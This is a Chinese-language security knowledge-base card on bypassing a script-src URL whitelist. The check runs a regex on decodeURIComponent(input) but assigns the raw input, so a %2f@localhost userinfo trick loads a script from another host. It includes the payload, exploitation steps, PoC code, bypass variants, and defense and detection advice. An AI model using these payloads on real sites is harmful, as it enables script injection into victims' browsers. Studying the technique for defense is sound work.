---
id: web-generic-xss-url-whitelist-decode-userinfo-at-script-src-bypass
title: script src 白名单先 decodeURIComponent 再正则、赋值却用原串：http://trusted.example%2f@localhost/x.js 借 userinfo @ 让浏览器实际加载 localhost
type: scenario
domain: web
path: web/generic/xss
technique: url-whitelist-decode-userinfo-at-script-src-bypass
tags:
- xss
- filter-bypass
- url-parsing
- script-src
- userinfo
- decodeuricomponent
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1343
  verified_at: '2026-12-17T03:28:37+08:00'
  notes: 已对照原文代码与 payload 核对：校验正则作用在 decodeURIComponent(input) 上、script.src 赋原串，payload 以 %2f 留在 userinfo 中借 @ 把 host 变为 localhost；卡内按通用域名 trusted.example 改写，机制与利用步骤一致。原文未写受影响版本，未设 affected_versions 正确。无来源字段，无平台/赛事名。
url: /docs/web/generic/xss/web-generic-xss-url-whitelist-decode-userinfo-at-script-src-bypass/
draft: false
kb_aliases:
- userinfo @ 绕过 URL 白名单
- decodeURIComponent 后正则 白名单绕过
- script src 白名单绕过
- '@localhost 加载外部 js'
- URL 解析差异 XSS
---

## 一句话结论

白名单正则作用在 `decodeURIComponent(input)` 上、`script.src` 却赋原始 input 时，可用 `http://trusted.example%2f@localhost/xss.js` 绕过：解码后是 `http://trusted.example/@localhost/xss.js`，匹配 `^(?:https?:)?\/\/trusted\.example\//i`；而浏览器 URL 解析把 `%2f` 留在 userinfo 里、以 `@` 为界取 host=localhost，脚本实际从 localhost 加载执行。

## 原理

- **校验与使用不是同一个字符串**：典型代码 `if (/^(?:https?:)?\/\/trusted\.example\//i.test(decodeURIComponent(input))) { s.src = input; }`；正则吃的是解码后的完整 URL，浏览器加载的却是未解码的原串。
- **userinfo 语法**：URL 的 authority 形如 `user:pass@host`。`http://trusted.example%2f@localhost/xss.js` 中 `trusted.example%2f` 是 userinfo（百分号编码的 `/` 在 userinfo 里合法），`@` 之后的 `localhost` 才是 host，请求发往 `http://localhost/xss.js`。
- **decodeURIComponent 制造的假象**：`%2f` 解码成 `/`，得到 `http://trusted.example/@localhost/xss.js`，看起来就是白名单域下的路径，正则前缀匹配通过。
- **为何浏览器不因 `%2f` 报错**：URL 规范只对 scheme/host 做百分号解码（host 里不允许 `%2f`），userinfo 保留 `%2f` 原样；因此浏览器不会像解码后那样把 `trusted.example` 当 host、`@localhost` 当路径。
- **前提**：攻击者控制一个可提供 JS 的 localhost/内网源（或任意被白名单外主机）并在受害者浏览器可达；页面允许把 input 直接当 script src。

## 触发条件

- 页面接受用户可控 URL，用正则（或字符串前缀）对 `decodeURIComponent(input)` 做白名单校验，之后把原始 input 赋给 `script.src`（或 `location.href` 等）。
- 校验前调用了 `decodeURIComponent`（长度变化、`%2f` 变成 `/`）。
- 攻击者可控一个主机能提供 `/xss.js`（如本地 localhost 服务、内网服务）。

## 利用步骤

1. 阅读校验逻辑，确认正则作用在 `decodeURIComponent(input)` 上且 `script.src = input`（未解码）。
2. 在 localhost 起一个返回 JS 的页面：`xss.js` 内容为 `alert(1)`（原文用 `prompt(1)`）。
3. 构造 `http://trusted.example%2f@localhost/xss.js` 作为 input：解码后 `http://trusted.example/@localhost/xss.js` 过正则，浏览器解析 host 为 `localhost`。
4. 提交后页面生成 `<script src="http://trusted.example%2f@localhost/xss.js">`，脚本从 localhost 加载并执行。

## PoC

```js
// 校验代码（形态）
if (/^(?:https?:)?\/\/trusted\.example\//i.test(decodeURIComponent(input))) {
    var script = document.createElement('script');
    script.src = input;           // 用的是原始 input，未解码
    return script.outerHTML;
}
```

```text
payload: http://trusted.example%2f@localhost/xss.js
decodeURIComponent(input) => http://trusted.example/@localhost/xss.js   (正则匹配)
浏览器解析 => userinfo=trusted.example%2f, host=localhost, path=/xss.js  (实际请求 localhost)
```

```js
// http://localhost/xss.js
alert(1)
```

## 变体与关联

- 变体：`%2f` 换成 `%5c`（Windows 解析差异）、`https:` 省略、大小写 scheme；若校验未 decode 可尝试 `trusted.example\@localhost` 一类解析差异；同类思路可打到 `location`/`iframe src`/重定向白名单。
- 关联：[[web-generic-xss-unescape-urlencoded-external-script-src-bypass]]（用编码隐藏 `//` 过字符串过滤）、[[web-generic-xss-redirect-url-check-indexof-regex-bypass]]（URL 校验弱匹配）。
- 边界：需要能控制一个被当作 host 的源（localhost/内网/自有域名）；若代码用 `new URL(input)` 比较 `origin` 或只允许固定路径则失效；CSP 仍可拦住外链脚本。

## 检测与防御

- 防御：不要对输入 `decodeURIComponent` 后再做白名单——应按浏览器同样的解析方式（`new URL(input)` 后比较 `url.origin === 'https://trusted.example'` 且 `username === ''`）；拒绝含 `@`/userinfo 的 URL；白名单只用精确 host 匹配（`url.hostname`）而不是字符串正则。
- 检测：日志里出现 `%2f@`、`%40`、URL 含 userinfo 的 script src；审计所有「decode 后校验、原串使用」的代码路径。

